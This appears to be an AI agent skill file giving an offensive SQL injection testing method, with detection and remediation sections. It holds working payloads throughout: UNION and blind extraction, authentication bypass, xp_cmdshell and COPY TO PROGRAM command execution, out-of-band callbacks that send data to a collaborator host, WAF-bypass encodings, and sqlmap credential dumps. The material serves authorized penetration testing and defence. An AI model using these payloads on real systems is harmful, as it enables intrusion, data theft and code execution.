---
name: godmode-sqli
description: "SQL injection for authorized web and API testing: detect and exploit error-based, UNION, boolean/time-based blind, out-of-band (OAST), second-order, and stacked-query SQLi across MySQL/MariaDB, PostgreSQL, MSSQL, Oracle, and SQLite, plus NoSQL, ORM, GraphQL, and JSON-operator injection. Covers input-vector mapping, DBMS fingerprinting, schema/data extraction, authentication bypass, privilege escalation and RCE paths, WAF/filter bypass, and sqlmap/ghauri automation. Load when testing a parameter, header, cookie, JSON field, or API filter that may reach a database, or when triaging a suspected SQLi."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API"
severity: critical
difficulty: intermediate
triggers:
  - "sql injection"
  - "sqli"
  - "blind sql injection"
  - "union based injection"
  - "sqlmap"
  - "database injection"
  - "error based sqli"
  - "waf bypass sql"
tags:
  - injection
  - database
  - web
  - owasp-top-10
mitre:
  - T1190
cwe:
  - CWE-89
  - CWE-943
owasp:
  - "A03:2021"
  - "A05:2025"
  - "WSTG-INPV-05"
capec:
  - CAPEC-66
tools:
  - sqlmap
  - ghauri
  - burp-suite
  - interactsh
  - hashcat
  - plormber
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-waf-bypass
  - godmode-rce
  - godmode-graphql
  - godmode-api-security
  - godmode-orm-leak
  - godmode-nosql-injection
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — SQL injection"
    url: "https://portswigger.net/web-security/sql-injection"
    kind: docs
  - title: "PortSwigger — SQL injection cheat sheet"
    url: "https://portswigger.net/web-security/sql-injection/cheat-sheet"
    kind: docs
  - title: "OWASP WSTG — Testing for SQL Injection (WSTG-INPV-05)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection"
    kind: standard
  - title: "PayloadsAllTheThings — SQL Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection"
    kind: research
  - title: "sqlmap — usage documentation"
    url: "https://github.com/sqlmapproject/sqlmap/wiki/Usage"
    kind: tool
  - title: "Claroty Team82 — JSON-based SQL injection WAF bypass"
    url: "https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf"
    date: "2022-12"
    kind: research
  - title: "PortSwigger Research — Top 10 web hacking techniques of 2024 (#2 protocol-level SQL smuggling)"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2024"
    date: "2025-02-04"
    kind: research
  - title: "PortSwigger Research — Top 10 web hacking techniques of 2025 (#2 ORM Leak)"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2025"
    date: "2026-02-05"
    kind: research
  - title: "Paul Gerste — SQL Injection Isn't Dead: Smuggling Queries at the Protocol Level (DEF CON 32)"
    url: "https://media.defcon.org/DEF%20CON%2032/DEF%20CON%2032%20presentations/DEF%20CON%2032%20-%20Paul%20Gerste%20-%20SQL%20Injection%20Isn%27t%20Dead%20Smuggling%20Queries%20at%20the%20Protocol%20Level.pdf"
    date: "2024-08-10"
    kind: talk
  - title: "Searchlight Cyber (Adam Kues) — A novel technique for SQL injection in PDO's prepared statements"
    url: "https://slcyber.io/research-center/a-novel-technique-for-sql-injection-in-pdos-prepared-statements/"
    date: "2025-07-21"
    kind: research
  - title: "elttam (Alex Brown) — ORM Leaking More Than You Joined For"
    url: "https://www.elttam.com/blog/leaking-more-than-you-joined-for/"
    date: "2025-12-18"
    kind: research
  - title: "James Kettle — Listen to the whispers: web timing attacks that actually work"
    url: "https://portswigger.net/research/listen-to-the-whispers-web-timing-attacks-that-actually-work"
    date: "2024-08-07"
    kind: research
  - title: "watchTowr Labs — Pre-auth SQLi to RCE in Fortinet FortiWeb Fabric Connector (CVE-2025-25257)"
    url: "https://labs.watchtowr.com/pre-auth-sql-injection-to-rce-fortinet-fortiweb-fabric-connector-cve-2025-25257/"
    date: "2025-07-11"
    kind: writeup
  - title: "Rapid7 — CVE-2025-1094: PostgreSQL psql SQL injection"
    url: "https://www.rapid7.com/blog/post/2025/02/13/cve-2025-1094-postgresql-psql-sql-injection-fixed/"
    date: "2025-02-13"
    kind: research
  - title: "Searchlight Cyber — Loose types sink ships: pre-auth SQLi in Halo ITSM"
    url: "https://www.slcyber.io/research/loose-types-sink-ships-pre-authentication-sql-injection-in-halo-itsm"
    date: "2025-04-02"
    kind: writeup
  - title: "PostgreSQL docs — COPY (server-file and PROGRAM roles)"
    url: "https://www.postgresql.org/docs/current/sql-copy.html"
    date: "2026-12"
    kind: docs
  - title: "Oracle MySQL blog — MySQL 9.0: time to abandon the weak authentication method"
    url: "https://blogs.oracle.com/mysql/post/mysql-90-its-time-to-abandon-the-weak-authentication-method"
    date: "2024-07-04"
    kind: blog
  - title: "hashcat — module sources and changes.txt (mode numbers)"
    url: "https://github.com/hashcat/hashcat/tree/master/src/modules"
    date: "2026-12"
    kind: tool
---

# SQL Injection — Offensive Testing Methodology

SQL injection remains a top-impact web flaw: a single injectable parameter can mean full database read/write, auth bypass, and sometimes code execution on the DB host. Modern targets rarely show you a raw error, so blind and out-of-band techniques, plus WAF-aware encoding, are where real engagements are won.

> **Authorization:** Only test parameters within a written, authorized scope. Data extraction and especially write/stacked-query/RCE paths can affect production — gate destructive actions and prefer safe PoCs. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map every input that can reach a query** — URL params, POST body, JSON fields, cookies, headers (`User-Agent`, `Referer`, `X-Forwarded-For`), `Authorization`/API-key/session-token values, API filters/sort params, GraphQL args, WebSocket messages. Filter/search APIs whose field names or operators you control are ORM Leak candidates (`godmode-orm-leak`).
2. **Probe** each vector: break the query (`'`, `"`, backslash), then prove logic control (boolean true/false pair), then timing, then OAST.
3. **Fingerprint the DBMS** from errors, timing functions, string concat, and version queries.
4. **Enumerate** schema → tables → columns → data via the richest channel available (error > UNION > boolean > time > OOB).
5. **Escalate** where in scope: auth bypass, DB-user privilege, file read/write, and RCE primitives.
6. **Prove impact safely**, then write it up with remediation (`godmode-reporting`).

---

## Reconnaissance & Surface Mapping

Catalog candidate sinks before firing payloads. Proxy the app through Burp and look for:

```text
# High-value vectors (anything reflected into a query)
?id=1            numeric context (often no quotes needed)
?name=foo        string context
?sort=col&order=asc   ORDER BY injection (column/keyword context)
Cookie: sess=...; tracking=...
Header: X-Forwarded-For, User-Agent, Referer
JSON: {"filter":{"status":"active"}}   # ORM/JSON operators
GraphQL: query { users(where:{name:"x"}) { id } }
Authorization: Bearer <token>    # token compared in SQL (FortiWeb CVE-2025-25257)
?filter[createdBy][resetToken][startsWith]=a   # ORM relational filter -> godmode-orm-leak
```

Numeric vs. string context decides your payloads: numeric needs no quote to break out; string needs a matching `'`/`"`.

---

## Detection & Triage

Start low-noise. Confirm the vuln before heavy extraction.

### Break then confirm (the reliable sequence)

```sql
-- 1. break the query (look for error / behavior change)
'      "      \      `
-- 2. prove you control the boolean (identical page vs. different page)
' AND 1=1-- -        ' AND 1=2-- -
1 AND 1=1            1 AND 1=2          -- numeric context
-- 3. prove execution with timing (only if boolean is ambiguous)
'||(SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--  -- PostgreSQL
```

A clean true/false page difference (step 2) is stronger and quieter than timing. Use timing only when there's no visible differential, and keep delays short (2–5s) to avoid false positives from network jitter — repeat to confirm.

### Timing primitives per DBMS

```sql
-- MySQL/MariaDB
' OR SLEEP(5)-- -
' OR IF(1=1,SLEEP(5),0)-- -
-- PostgreSQL
'; SELECT pg_sleep(5)--
-- MSSQL
'; WAITFOR DELAY '0:0:5'--
-- Oracle
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
-- SQLite (no sleep; use heavy computation)
' AND 1=(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c LIMIT 10000000) SELECT COUNT(*) FROM c)-- -
```

### Conditional-error oracle (no page diff, timing noisy)

```sql
-- error only when COND is true (PortSwigger cheat sheet)
SELECT CASE WHEN (COND) THEN TO_CHAR(1/0) ELSE NULL END FROM dual            -- Oracle
SELECT CASE WHEN (COND) THEN 1/0 ELSE NULL END                               -- MSSQL
1 = (SELECT CASE WHEN (COND) THEN 1/(SELECT 0) ELSE NULL END)                -- PostgreSQL
SELECT IF(COND,(SELECT table_name FROM information_schema.tables),'a')       -- MySQL (subquery returns >1 row)
```

### Sub-millisecond timing (single-packet attack)

When `SLEEP` keywords are blocked or jitter hides small delays, send control/payload pairs (up to about 50) in one HTTP/2 packet with Burp's single-packet attack or Turbo Intruder and record which response returns first. Consistent ordering (Kettle used about 80%) shows a real difference; gaps of about 200 microseconds were detected (Kettle, 2024-08-07).

### Out-of-band (OAST) — when blind is truly blind

Use when there's no differential and no reliable timing (e.g. async/queued queries). Trigger a DNS/HTTP callback to a collaborator (Burp Collaborator / interactsh):

```sql
-- MSSQL
'; EXEC master..xp_dirtree '\\<id>.oast.site\a'--
-- Oracle (UTL_INADDR needs elevated privileges on patched Oracle; the XXE EXTRACTVALUE(xmltype(...)) form in arsenal.md works unpatched without it)
' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS('<id>.oast.site')) IS NOT NULL--
-- PostgreSQL (superuser or pg_execute_server_program)
'; COPY (SELECT '') TO PROGRAM 'nslookup <id>.oast.site'--
-- MySQL (Windows, UNC path via LOAD_FILE)
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.<id>.oast.site\\a'))-- -
```

Data-exfiltrating OAST variants (MSSQL `xp_dirtree`, PostgreSQL plpgsql, Oracle XXE, MySQL UNC) are in [arsenal.md](arsenal.md) section 12.

---

## DBMS Fingerprinting

| Signal | MySQL | PostgreSQL | MSSQL | Oracle |
|---|---|---|---|---|
| String concat | `CONCAT()` / `' '` | `||` | `+` | `||` |
| Comment | `-- -`, `#`, `/* */` | `--`, `/* */` | `--`, `/* */` | `--`, `/* */` |
| Version | `@@version` | `version()` | `@@version` | `banner FROM v$version` |
| Substring | `SUBSTRING()` | `SUBSTRING()` | `SUBSTRING()` | `SUBSTR()` |
| From no table | (optional) | (optional) | (optional) | `FROM dual` |
| Rows limit | `LIMIT n` | `LIMIT n` | `TOP n` / `OFFSET..FETCH` | `FETCH FIRST n ROWS` / `ROWNUM` |

---

## Exploitation

### UNION-based (fastest when output is reflected)

```sql
-- 1. find column count (increment until no error / page stabilizes)
' ORDER BY 1-- -   ' ORDER BY 2-- -   ...
' UNION SELECT NULL-- -    ' UNION SELECT NULL,NULL-- -   ...
-- 2. find a string-compatible column
' UNION SELECT 'a',NULL,NULL-- -
-- 3. pull data (MySQL example)
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables-- -
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT CONCAT(username,0x3a,password),NULL,NULL FROM users-- -
```

Oracle needs a `FROM`: `' UNION SELECT table_name,NULL FROM all_tables--`.

### Error-based (leak data inside error messages)

```sql
-- MySQL / MariaDB (extractvalue / updatexml XPATH error, still current)
' AND extractvalue(1,concat(0x7e,(SELECT version())))-- -
-- PostgreSQL (cast error)
' AND 1=CAST((SELECT version()) AS int)-- -
-- MSSQL (conversion error)
' AND 1=CONVERT(int,(SELECT @@version))-- -
```

### Boolean/time-based blind (extract one bit at a time)

```sql
-- confirm first char of a value; binary-search the ASCII code
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')>'m'-- -
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64-- -
```

Automate the bit-banging — don't do it by hand (see sqlmap below).

### Second-order SQLi

Payload is stored on one request (e.g. registration `username = admin'-- -`) and executes when a *different* code path later uses it unsanitized (profile update, password reset). Test by injecting into stored fields and watching downstream features. sqlmap: `--second-url` / `--second-req`.

### Authentication bypass

```sql
' OR 1=1-- -
admin'-- -
admin'/*
' OR '1'='1'-- -       -- when the app string-concats username/password into the query
```

### Stacked queries & escalation (high-impact — gate it)

```sql
-- MSSQL: enable and run OS commands (if xp_cmdshell available + privileges)
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami'--
-- PostgreSQL: COPY ... TO PROGRAM (superuser or pg_execute_server_program; file COPY: pg_read_server_files /
-- pg_write_server_files). Check roles: SELECT rolname FROM pg_roles WHERE pg_has_role(current_user, oid, 'member');
'; COPY (SELECT 'pwn') TO PROGRAM 'id'--
-- MySQL: file read/write (FILE priv, secure_file_priv permitting)
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
' UNION SELECT 'gm-canary' INTO OUTFILE '/var/www/html/gm-<id>.txt'-- -     -- canary, not a webshell
```

RCE/file-write is destructive and often out of a report's safe scope — see `godmode-rce` and get explicit approval first.

### Prepared statements are not always safe

- **PHP PDO emulated prepares** (default for pdo_mysql): PDO's own scanner finds placeholders. If a hand-escaped fragment (backtick identifier, manually escaped string) sits in the same query as a bound `?`, a NULL byte can break the scanner so an injected `?` gets bound into the identifier context. Low-impact probes: `col=%00` (syntax error), `col=?%00` ("number of bound variables does not match"), `col=?%23%00`. PHP 8.4 has per-driver scanners and is much harder; <= 8.3 is easier. Fix: `PDO::ATTR_EMULATE_PREPARES => false` (or `$pdo->quote()`, which escapes NUL) and never mix hand-built fragments with binds (Kues, Searchlight Cyber, 2025-07-21).
- **Protocol-level smuggling:** drivers that overflow a 32-bit length on a > 4 GB query/bind message let attacker bytes become new wire-protocol messages even with parameterized queries (pgx CVE-2024-27304, Npgsql CVE-2024-32655; Gerste, DEF CON 32). White-box version check only: multi-GB requests are a DoS risk.
- **Escaped input fed to `psql`** (CVE-2025-1094): libpq escaping mishandled invalid UTF-8, so "escaped" input passed to the psql CLI could still inject, and `\!` runs OS commands.
- **Typed stacks:** send a string or object where an integer is expected on endpoints taking loose JSON (`Dictionary<string,object>`): Halo ITSM pre-auth SQLi (Searchlight 2025-04-02).
- **Django kwargs sinks:** a request-controlled dict expanded as `**kwargs` into `filter()/exclude()/get()/Q()` (CVE-2025-64459), `annotate()/alias()` with `FilteredRelation` (CVE-2025-57833) or JSONField `values()` keys (CVE-2024-42005). Grep for `**request.GET`, `**request.data`, `**json.loads(`.
- **Restricted-charset token sinks:** FortiWeb read `Bearer %128s` and built `... where token='%s'`: no spaces (use `/**/`), 128-char cap, boolean probe `Authorization: Bearer AAAAAA'or'1'='1` (watchTowr 2025-07-11).

### NoSQL, ORM Leak, GraphQL

```text
# MongoDB operator injection (JSON body) — full set in godmode-nosql-injection
{"username":"admin","password":{"$ne":null}}
{"username":{"$regex":"^a"},"password":{"$ne":1}}
# ORM Leak (#2 of PortSwigger Top 10 2025): you control filter field names/relations/operators, not SQL syntax.
?filter[createdBy][resetToken][startsWith]=06        # Prisma-style relational filter (elttam)
GET /api/v2.0/users?q=password=~<prefix>             # Harbor ORM leak (CVE-2025-30086)
# Methodology, oracles (length/error/time) and deny-list bypasses: godmode-orm-leak
# GraphQL arg reaching a raw query — treat the arg as a normal SQLi sink
```

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-12 | **ORM Leak** (Brown, elttam; #2 of PortSwigger Top 10 2025) | Django, Prisma, Beego/Harbor, Ransack, Sequelize, EF, OData | Filter on secret fields through relations, leak by length/error/time oracle; see `godmode-orm-leak` |
| 2025-07 | **PDO emulated-prepare misparse** (Kues) | PHP <= 8.3 PDO with emulation on | `%00` / `?%00` probes above — Searchlight Cyber |
| 2024-08 | **Protocol-level SQL smuggling** (Gerste; #2 of Top 10 2024) | pgx < 4.18.2 / 5.x < 5.5.4, Npgsql < 8.0.3 (per branch); Gerste also reports the Rust mongodb driver (fixed 2.8.2) | > 4 GB message length overflow; white-box only — DEF CON 32 |
| 2024-08 | **Single-packet timing oracle** (Kettle) | HTTP/2 targets | about 200 µs differences detectable — PortSwigger |
| 2022-12 | **JSON-in-SQL WAF bypass** (Team82) | signature WAFs | Palo Alto, F5, AWS, Cloudflare, Imperva added JSON parsing after disclosure; still test other and self-hosted WAFs. Canonical payloads: `godmode-waf-bypass` [bypasses.md](../godmode-waf-bypass/bypasses.md) |

| CVE | Product / affected | Vector |
|---|---|---|
| CVE-2025-25257 | Fortinet FortiWeb 7.0.0-7.0.10, 7.2.0-7.2.10, 7.4.0-7.4.7, 7.6.0-7.6.3 | Pre-auth SQLi in `Authorization: Bearer` on `/api/fabric/device/status`; `INTO OUTFILE` `.pth` → RCE |
| CVE-2025-1094 | PostgreSQL libpq < 17.3 / 16.7 / 15.11 / 14.16 / 13.19 | Escaped input still injectable via psql; `\!` → OS commands |
| CVE-2024-27304 / CVE-2024-32655 | Go pgx; .NET Npgsql | Protocol message length overflow (smuggling) |
| CVE-2025-30086 | CNCF Harbor 2.12.x < 2.12.4, 2.13.x < 2.13.1 | ORM leak via `q` filter on `/api/v2.0/users` |
| CVE-2025-64459 / CVE-2025-57833 / CVE-2024-42005 | Django (4.2, 5.0-5.2 branches) | `_connector` kwargs, `FilteredRelation` aliases, JSONField `values()` keys |
| CVE-2024-42327 | Zabbix 6.0.0-6.0.31, 6.4.0-6.4.16, 7.0.0-7.0.1 | Any API user → SQLi in `CUser.addRelatedObjects` |
| CVE-2025-24799 | GLPI 10.0.0 to < 10.0.18 | Unauthenticated SQLi via inventory endpoint |
| CVE-2024-29824 | Ivanti EPM 2022 SU5 and prior | Unauthenticated SQLi → code execution (same network) |
| CVE-2025-57819 | FreePBX 15 < 15.0.66, 16 < 16.0.89, 17 < 17.0.3 | Unauthenticated admin access + DB manipulation → RCE |
| CVE-2025-26794 | Exim 4.98 < 4.98.1 (SQLite hints + ETRN serialization) | Remote SQLi outside the web tier |
| CVE-2024-27956 | WordPress Automatic plugin through 3.92.0 | SQLi in a widely deployed plugin |
| CVE-2023-34362 | Progress MOVEit Transfer (before 2021.0.6 / 2021.1.4 / 2022.0.4 / 2022.1.5 / 2023.0.1) | Unauthenticated SQLi, mass-exploited 2023 |

All CVE rows were checked against cvelistV5 records on 2026-12-31.

Before reporting a CVE-specific vector, verify the CVE number and affected versions against the vendor advisory — do not cite from memory.

---

## Payload Arsenal

The curated payloads above cover the common path. The **full, copy-paste arsenal** — every DBMS variant for detection, time/boolean/error/UNION extraction, auth bypass, NoSQL/ORM operator injection, stacked-query escalation, and per-DBMS data/hash targets — is in [`arsenal.md`](arsenal.md) in this skill folder. Load it when you need the exhaustive set for a specific DBMS/context.

## WAF / Filter / Defense Bypass

```sql
'/**/OR/**/1=1-- -      'OR(1)=(1)-- -      '%0aOR%0a1=1-- -          -- whitespace alternatives
'UnIoN/**/SeLeCt/**/1-- -      '/*!50000UNION*/ SELECT 1-- -           -- case / MySQL versioned comment
'UNIOUNIONN SELSELECTECT 1-- -                                       -- one-pass keyword strip
```

SQL-syntax bypasses (whitespace, comments, keyword, logical, restricted-charset, timing without `SLEEP`) are in [bypasses.md](bypasses.md). Transport and WAF-parser bypasses (JSON-in-SQL, sqlmap tamper sets, chunked, body-size limits, multipart, charset, origin-IP) have one canonical copy in `godmode-waf-bypass` ([bypasses.md](../godmode-waf-bypass/bypasses.md)). Fingerprint the WAF (`wafw00f`) and craft against observed behaviour.

---

## Proving Impact (Safe PoC)

- Prefer reading a **non-sensitive, verifiable fact**: `@@version`, `current_user`, `database()`, row count of a benign table.
- For data exposure, extract a single planted canary or the schema (table/column names) rather than dumping customer PII.
- Screenshot the request/response and the extracted value with a timestamp. Never run write/DROP/RCE payloads to "prove it" unless explicitly authorized.

## sqlmap / ghauri automation

```bash
# capture the exact request in Burp, save to req.txt, then:
sqlmap -r req.txt --batch --risk=2 --level=3 --dbms=postgresql \
       --technique=BEUST --threads=5 --banner --current-user --current-db
# enumerate then target
sqlmap -r req.txt --batch --tables -D appdb
sqlmap -r req.txt --batch --dump -D appdb -T users -C username,password
# through Burp proxy / with WAF tamper scripts
sqlmap -r req.txt --proxy=http://127.0.0.1:8080 --tamper=space2comment,between
# second-order
sqlmap -r req.txt --second-req=profile.txt --batch
# ghauri (fast blind alternative; recent 1.3.x-1.4.x releases add -m multi-target, --random-agent, JSON list bodies)
ghauri -r req.txt --dbs --batch
```

Tamper selection by WAF behaviour lives in `godmode-waf-bypass`. Neither sqlmap nor ghauri detects ORM Leak; for time-based ORM leaks see elttam's `plormber` (author describes it as a PoC).

Keep `--risk`/`--level` proportionate to scope; high risk enables stacked/time-heavy tests that add load.

---

## Detection / Defender View

- **In logs:** quote characters, SQL keywords and comment sequences in parameters; bursts of near-identical requests with incrementing offsets (blind extraction); repeated `SLEEP`/`pg_sleep`/`WAITFOR` → response-time spikes; DNS lookups to unfamiliar domains (OAST); `xp_cmdshell`/`COPY ... TO PROGRAM` in DB audit logs.
- **Signatures/queries:** WAF rules (OWASP CRS 942xxx) on SQLi patterns; DB audit for `UNION SELECT`, `information_schema` access from the app account, use of `LOAD_FILE`/`INTO OUTFILE`, privilege changes (`sp_configure`).
- **Hunt:** app-DB account suddenly reading `information_schema`/`pg_catalog`, abnormal query latency distribution, errors containing SQL syntax surfacing to users.

## Remediation

- **Parameterized queries / prepared statements everywhere** — the only robust fix. Never build SQL by string concatenation.
- **ORM safely:** avoid raw-SQL escape hatches (`.raw()`, `extra()`, string fragments); allowlist filterable fields and operators, exclude secrets from filter/search APIs, and never expand request dicts into ORM `**kwargs` (Django CVE-2024-42005 / CVE-2025-57833 / CVE-2025-64459).
- **Drivers and prepares:** disable PDO emulated prepares; keep DB drivers patched (pgx >= 4.18.2 / 5.5.4, Npgsql >= 8.0.3 or branch fix, Rust mongodb >= 2.8.2 per Gerste) and cap request size before decompression; upgrade PostgreSQL client tools for CVE-2025-1094.
- **Least privilege:** the app's DB account should not be `superuser`/`sa`, nor have `FILE`/`xp_cmdshell`; disable dangerous features (`xp_cmdshell`, `COPY ... TO PROGRAM`, `LOAD_FILE` via `secure_file_priv`).
- **Allowlist** for non-parameterizable positions (column/table names, `ORDER BY`) — map user input to a fixed set.
- **Defense in depth:** WAF (as a speed bump, not the fix), generic error pages, and DB query/anomaly monitoring.

## Engagement Cheatsheet

```bash
# 1. break + confirm
'  →  ' AND 1=1-- -  vs  ' AND 1=2-- -
# 2. timing fallback
' OR SLEEP(5)-- -   (MySQL)   '; WAITFOR DELAY '0:0:5'--  (MSSQL)
# 3. fingerprint
@@version | version() | banner FROM v$version
# 4. automate safely
sqlmap -r req.txt --batch --level=3 --risk=2 --banner --current-user --dbs
# 5. prove impact with a safe read, screenshot, write up with remediation
```

## Pitfalls & OPSEC

- Time-based tests give false positives on jittery networks — repeat and compare against a 0s baseline.
- Comment style matters: `-- ` needs a trailing space; `-- -` is the safe form; `#` is MySQL-only and must be URL-encoded (`%23`).
- WAFs may block on first signature — fingerprint the WAF and craft, don't spray.
- Stacked queries aren't supported by every driver/DBMS (classic PHP+MySQL often disallows them) — don't assume.
- Heavy sqlmap runs generate load and logs; align `--level/--risk/--threads` with the rules of engagement.
- Prepared statements are not automatically safe: check emulation, mixed hand-built fragments and driver version.
- Protocol-smuggling tests need multi-GB requests: DoS risk, white-box only unless explicitly approved.

## Key References

- CWE-89 (SQLi), CWE-943 (improper neutralization in data query logic); OWASP A03:2021 / A05:2025; WSTG-INPV-05; CAPEC-66; ATT&CK T1190.
- PortSwigger Web Security Academy — SQL injection, and the SQLi cheat sheet — https://portswigger.net/web-security/sql-injection
- OWASP WSTG — Testing for SQL Injection — https://owasp.org/www-project-web-security-testing-guide/
- PayloadsAllTheThings — SQL Injection — https://github.com/swisskyrepo/PayloadsAllTheThings
- sqlmap usage — https://github.com/sqlmapproject/sqlmap/wiki/Usage
- Claroty Team82 — JSON-based SQLi WAF bypass (2022) — https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf
- PortSwigger Top 10 of 2024 / 2025 — https://portswigger.net/research/top-10-web-hacking-techniques-of-2024 , https://portswigger.net/research/top-10-web-hacking-techniques-of-2025
- Gerste — protocol-level SQL smuggling (DEF CON 32, 2024-08) — https://media.defcon.org/DEF%20CON%2032/DEF%20CON%2032%20presentations/DEF%20CON%2032%20-%20Paul%20Gerste%20-%20SQL%20Injection%20Isn%27t%20Dead%20Smuggling%20Queries%20at%20the%20Protocol%20Level.pdf
- Kues — SQLi in PDO prepared statements (2025-07-21) — https://slcyber.io/research-center/a-novel-technique-for-sql-injection-in-pdos-prepared-statements/
- Brown — ORM Leak (2025-12-18) — https://www.elttam.com/blog/leaking-more-than-you-joined-for/
- Kettle — Listen to the whispers (2024-08-07) — https://portswigger.net/research/listen-to-the-whispers-web-timing-attacks-that-actually-work
- watchTowr — FortiWeb CVE-2025-25257 (2025-07-11) — https://labs.watchtowr.com/pre-auth-sql-injection-to-rce-fortinet-fortiweb-fabric-connector-cve-2025-25257/
- Rapid7 — CVE-2025-1094 (2025-02-13) — https://www.rapid7.com/blog/post/2025/02/13/cve-2025-1094-postgresql-psql-sql-injection-fixed/ ; Searchlight — Halo ITSM (2025-04-02) — https://www.slcyber.io/research/loose-types-sink-ships-pre-authentication-sql-injection-in-halo-itsm
- PostgreSQL COPY docs — https://www.postgresql.org/docs/current/sql-copy.html ; MySQL 9.0 auth change — https://blogs.oracle.com/mysql/post/mysql-90-its-time-to-abandon-the-weak-authentication-method
- Related skills: `godmode-orm-leak`, `godmode-nosql-injection`, `godmode-waf-bypass`
